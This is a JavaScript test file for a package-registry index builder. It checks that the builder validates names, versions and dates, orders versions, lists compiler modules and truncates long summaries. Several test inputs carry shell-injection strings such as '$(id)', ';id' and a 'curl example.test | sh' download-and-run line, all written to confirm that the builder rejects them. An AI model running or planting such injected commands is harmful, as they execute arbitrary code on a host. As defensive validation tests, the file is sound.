import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { zip } from '../src/app/core/archive/zip.testing.ts';

const script = fileURLToPath(new URL('build-registry-index.mjs', import.meta.url));
const work = mkdtempSync(join(tmpdir(), 'vela-index-'));
after(() => rmSync(work, { recursive: true }));

/** Runs the script on a registry with one archive, and returns what it says about it. */
async function index(manifest, feed = {}) {
  const registry = join(mkdtempSync(join(work, 'case-')), 'registry');
  mkdirSync(join(registry, 'packages'), { recursive: true });
  mkdirSync(join(registry, 'v3'));
  writeFileSync(join(registry, 'feed.json'), JSON.stringify(feed));
  if (manifest) {
    const archive = await zip({ 'vpkg.json': JSON.stringify(manifest), 'vela.toml': '[package]\n' });
    writeFileSync(join(registry, 'packages', 'a.vpkg'), Buffer.from(await archive.arrayBuffer()));
  }
  const env = { ...process.env, VELA_COMPILER: '' };
  const { status, stderr } = spawnSync(process.execPath, [script, registry], { encoding: 'utf8', env });
  return { status, stderr };
}

for (const manifest of [
  { name: 'acme.$(id)', version: '1.0.0' },
  { name: 'acme.math', version: '1.0.0;id' },
  { name: 'acme.math`id`', version: '1.0.0' },
  { version: '1.0.0' },
  { name: 'acme.math', version: null },
]) {
  test(`refuses ${JSON.stringify(manifest)}`, async () => {
    const { status, stderr } = await index(manifest);
    assert.equal(status, 1);
    assert.match(stderr, /registry\/packages\/a\.vpkg: .* is not a valid package name and version/);
  });
}

test('refuses a fingerprint that is not a hash', async () => {
  const { status, stderr } = await index(null, { rootFingerprint: 'ab12; curl example.test | sh' });
  assert.equal(status, 1);
  assert.match(stderr, /rootFingerprint must have 64 lowercase hexadecimal digits/);
});

test('goes on to the other rules when the name and the version are valid', async () => {
  const { status, stderr } = await index({ name: 'acme.math', version: '1.0.0' });
  assert.equal(status, 1);
  assert.match(stderr, /the archive says acme\.math 1\.0\.0, so it must be registry\/packages\/acme\.math\/1\.0\.0\/acme\.math\.1\.0\.0\.vpkg/);
});

/** Runs the script on a registry whose installable feed has the same archives, as export-registry.mjs leaves it. */
async function complete(manifests, registry = join(mkdtempSync(join(work, 'case-')), 'registry'), compiler = '') {
  const feed = join(registry, 'v3');
  for (const { name, version, beside = {}, ...project } of manifests) {
    const table = Object.entries(project).map(([key, value]) => `${key} = ${JSON.stringify(value)}\n`);
    const archive = await zip({
      'vpkg.json': JSON.stringify({ name, version }),
      'vela.toml': `[package]\n${table.join('')}`,
      'README.md': `# ${name} ${version}\n`,
    });
    const bytes = Buffer.from(await archive.arrayBuffer());
    const source = join(registry, 'packages', name, version);
    const exported = join(feed, 'packages', name, version);
    for (const folder of [source, exported]) mkdirSync(folder, { recursive: true });
    writeFileSync(join(source, `${name}.${version}.vpkg`), bytes);
    writeFileSync(join(source, 'manifest.json'), JSON.stringify(beside));
    writeFileSync(join(exported, 'package.vlpkg'), bytes);
    writeFileSync(join(exported, 'manifest.json'), JSON.stringify({ dependencies: [] }));
  }
  const env = { ...process.env, VELA_COMPILER: compiler };
  const { status, stderr } = spawnSync(process.execPath, [script, registry], { encoding: 'utf8', env });
  const read = (path) => JSON.parse(readFileSync(join(feed, 'query', path), 'utf8'));
  return { registry, status, stderr, read, files: () => readdirSync(join(feed, 'query', 'packages')).sort() };
}

test('writes a short list, and one file for each package with all its versions', async () => {
  const { status, read, files } = await complete([
    { name: 'acme.math', version: '1.9.0', summary: 'Old' },
    { name: 'acme.math', version: '1.10.0', summary: 'Sums', release_notes: 'Faster' },
    { name: 'acme.math', version: '2.0.0-beta', summary: 'Soon' },
    { name: 'Acme.Text', version: '1.0.0', description: 'Words' },
  ]);
  assert.equal(status, 0);

  const { count, data } = read('packages.json');
  assert.equal(count, 2);
  assert.deepEqual(data.map(({ id, versions }) => [id, versions.map((item) => item.version)]), [['Acme.Text', ['1.0.0']], ['acme.math', ['1.10.0']]]);
  assert.deepEqual(data.map(({ versions: [{ manifest }] }) => manifest.summary), ['Words', 'Sums']);
  for (const { versions: [{ manifest }] } of data) assert.ok(!('readme' in manifest || 'releaseNotes' in manifest));

  assert.deepEqual(files(), ['acme.math.json', 'acme.text.json']);
  const { latestVersion, versions } = read('packages/acme.math.json');
  assert.equal(latestVersion, '1.10.0');
  assert.deepEqual(versions.map((item) => item.version), ['2.0.0-beta', '1.10.0', '1.9.0']);
  assert.equal(versions[1].manifest.readme, '# acme.math 1.10.0\n');
  assert.equal(versions[1].manifest.releaseNotes, 'Faster');
});

/** A folder with the packages of a release of the compiler, as text of vela.toml for each name. */
function compilerWith(packages) {
  const folder = mkdtempSync(join(work, 'compiler-'));
  for (const [name, toml] of Object.entries(packages)) {
    mkdirSync(join(folder, 'packages', name), { recursive: true });
    writeFileSync(join(folder, 'packages', name, 'vela.toml'), toml);
    writeFileSync(join(folder, 'packages', name, 'README.md'), `# ${name} of the compiler\n`);
  }
  return folder;
}

const moduleToml = (name, version, summary = 'Sums') =>
  `[package]\nname = "${name}"\nversion = "${version}"\nkind = "source-library"\nsummary = "${summary}"\ntags = "core, math"\n`;

test('shows the modules of the newest compiler without an archive', async () => {
  const compiler = compilerWith({
    'vela.core.math': moduleToml('vela.core.math', '0.15.0', 'Sums and roots'),
    'vela.core.new': moduleToml('vela.core.new', '0.15.0'),
    'vela.std.log': moduleToml('vela.std.log', '9.0.0'),
  });
  const { status, stderr, read, files } = await complete(
    [{ name: 'vela.core.math', version: '0.14.0', summary: 'Sums' }, { name: 'vela.std.log', version: '0.1.0' }], undefined, compiler);
  assert.equal(status, 0, stderr);

  const { data } = read('packages.json');
  assert.deepEqual(data.map((item) => [item.id, item.latestVersion, item.listed]), [
    ['vela.core.math', '0.15.0', true],
    ['vela.core.new', '0.15.0', true],
    ['vela.std.log', '0.1.0', true], // it is installed, so only its archive counts
  ]);
  assert.equal(data[0].versions[0].manifest.summary, 'Sums and roots');
  assert.deepEqual(data[0].versions[0].manifest.tags, ['core', 'math']);
  assert.deepEqual(files(), ['vela.core.math.json', 'vela.core.new.json', 'vela.std.log.json']);

  const [newest, published] = read('packages/vela.core.math.json').versions;
  assert.equal(newest.manifest.readme, '# vela.core.math of the compiler\n');
  assert.equal(newest.manifest.packageType, 'source-library');
  assert.ok(!('downloadUrl' in newest || 'sha256' in newest || 'size' in newest));
  assert.equal(published.version, '0.14.0');
  assert.ok(published.downloadUrl);
});

test('an archive of the same version stays, because it can be downloaded', async () => {
  const compiler = compilerWith({ 'vela.core.math': moduleToml('vela.core.math', '0.14.0') });
  const { status, read } = await complete([{ name: 'vela.core.math', version: '0.14.0' }], undefined, compiler);
  assert.equal(status, 0);
  const { versions } = read('packages/vela.core.math.json');
  assert.equal(versions.length, 1);
  assert.ok(versions[0].downloadUrl);
  assert.equal(versions[0].manifest.readme, '# vela.core.math 0.14.0\n');
});

test('does not offer a module that left the compiler', async () => {
  const compiler = compilerWith({ 'vela.core.math': moduleToml('vela.core.math', '0.15.0') });
  const { read } = await complete([{ name: 'vela.core.gone', version: '0.14.0' }, { name: 'acme.math', version: '1.0.0' }], undefined, compiler);
  assert.deepEqual(read('packages.json').data.map((item) => [item.id, item.listed]), [
    ['acme.math', true],
    ['vela.core.gone', false],
    ['vela.core.math', true],
  ]);
});

test('refuses a module of the compiler that has no files', async () => {
  const compiler = compilerWith({ 'vela.core.math': moduleToml('vela.core.math', '0.15.0') });
  mkdirSync(join(compiler, 'packages', 'vela.core.text'));
  rmSync(join(compiler, 'packages', 'vela.core.math', 'README.md'));
  const { status, stderr } = await complete([{ name: 'acme.math', version: '1.0.0' }], undefined, compiler);
  assert.equal(status, 1);
  assert.match(stderr, /vela\.core\.math: it must have a README\.md[^]*vela\.core\.text: it must have/);
});

for (const [what, packages, message] of [
  ['a folder without modules', { 'vela.std.log': moduleToml('vela.std.log', '0.1.0') }, /has no vela\.core\.\* package/],
  ['a module with another name', { 'vela.core.math': moduleToml('vela.core.text', '0.15.0') }, /with the name vela\.core\.math and a valid version/],
  ['a module with the address of another page', { 'vela.core.math.html': moduleToml('vela.core.math.html', '0.15.0') }, /would take the address of another page/],
  ['a version with the address of another page', { 'vela.core.math': moduleToml('vela.core.math', '0.15.0.html') }, /would take the address of another page/],
  ['a module without a valid version', { 'vela.core.math': moduleToml('vela.core.math', '../0.15') }, /with the name vela\.core\.math and a valid version/],
]) {
  test(`refuses ${what} in the compiler`, async () => {
    const { status, stderr } = await complete([{ name: 'acme.math', version: '1.0.0' }], undefined, compilerWith(packages));
    assert.equal(status, 1);
    assert.match(stderr, message);
  });
}

test('says that a package without listed versions is not listed', async () => {
  const { read } = await complete([{ name: 'acme.math', version: '1.0.0', beside: { listed: false } }]);
  assert.equal(read('packages.json').data[0].listed, false);
  assert.equal(read('packages/acme.math.json').versions[0].listed, false);
});

test('does not keep the file of a package that is no longer there', async () => {
  const { registry } = await complete([{ name: 'acme.math', version: '1.0.0' }]);
  for (const folder of ['packages', 'v3']) rmSync(join(registry, folder, ...(folder === 'v3' ? ['packages'] : []), 'acme.math'), { recursive: true });
  const { status, files } = await complete([{ name: 'acme.text', version: '1.0.0' }], registry);
  assert.equal(status, 0);
  assert.deepEqual(files(), ['acme.text.json']);
});

test('the site has the feed that was checked and nothing else', async () => {
  const { registry } = await complete([{ name: 'acme.math', version: '1.0.0' }]);
  const resources = [{ '@id': 'https://packages.example.test/gallery/registry/v3/', '@type': 'PackageBaseAddress/3.0.0' }];
  writeFileSync(join(registry, 'v3', 'index.json'), JSON.stringify({ resources }));
  const site = mkdtempSync(join(work, 'site-'));
  writeFileSync(join(site, 'main-A.js'), '');
  writeFileSync(join(site, 'index.html'), `<html><head><title>Vela Packages</title><meta name="description" content="Text."/></head>
    <body><app-root></app-root><noscript>Needs JavaScript.</noscript></body></html>`);
  const stray = join(site, 'registry', 'v3', 'tuf');
  mkdirSync(stray, { recursive: true });
  writeFileSync(join(stray, '2.root.json'), 'a file of the build');

  const prepare = fileURLToPath(new URL('prepare-pages.mjs', import.meta.url));
  const { status, stderr } = spawnSync(process.execPath, [prepare, site, registry], { encoding: 'utf8' });
  assert.equal(status, 0, stderr);
  assert.ok(readdirSync(join(site, 'packages')).includes('acme.math.html'));
  assert.ok(readdirSync(join(site, 'registry', 'v3')).includes('index.json'));
  assert.ok(!existsSync(stray));
});

test('refuses two packages that share an address', async (context) => {
  const manifests = [{ name: 'Acme.Math', version: '1.0.0' }, { name: 'acme.math', version: '1.0.0' }];
  const { registry, status, stderr } = await complete(manifests);
  if (readdirSync(join(registry, 'packages')).length === 1) return context.skip('the disk does not tell apart the two folders');
  assert.equal(status, 1);
  assert.match(stderr, /registry\/packages has Acme\.Math and acme\.math, which are the same package/);
});

for (const manifest of [
  { name: 'index', version: '1.0.0' },
  { name: 'acme.math.html', version: '1.0.0' },
  { name: 'acme.math', version: '1.0.0.HTML' },
]) {
  test(`refuses ${manifest.name} ${manifest.version}, whose page has the address of another one`, async () => {
    const { status, stderr } = await complete([manifest]);
    assert.equal(status, 1);
    assert.match(stderr, /would take the address of another page/);
  });
}

for (const beside of [{ listed: 'no' }, { publishedAt: 1766361600 }, { publishedAt: 'foo 5' }, { publishedAt: '2026-13-01T00:00:00Z' }]) {
  test(`refuses ${JSON.stringify(beside)} next to an archive`, async () => {
    const { status, stderr } = await complete([{ name: 'acme.math', version: '1.0.0', beside }]);
    assert.equal(status, 1);
    assert.match(stderr, /"listed" must be true or false, and "publishedAt" a date such as/);
  });
}

test('keeps the date next to an archive', async () => {
  const publishedAt = '1970-01-01T00:00:00Z';
  const { read } = await complete([{ name: 'acme.math', version: '1.0.0', beside: { publishedAt } }, { name: 'acme.text', version: '1.0.0', beside: null }]);
  assert.deepEqual(read('packages.json').data.map(({ versions: [{ manifest }] }) => manifest.publishedAt), [publishedAt, undefined]);
});

test('one package cannot fill the list that every visitor downloads', async () => {
  const long = await complete([{ name: 'acme.math', version: '1.0.0', summary: '  ', description: `Sums ${'and more '.repeat(9000)}` }]);
  const { summary } = long.read('packages.json').data[0].versions[0].manifest;
  assert.equal(summary.length, 300);
  assert.match(summary, /^Sums and more .*…$/);

  const { status, stderr } = await complete([{ name: 'acme.math', version: '1.0.0', title: 'Sums '.repeat(9000) }]);
  assert.equal(status, 1);
  assert.match(stderr, /acme\.math 1\.0\.0: the title, .* are too long for the list/);
});
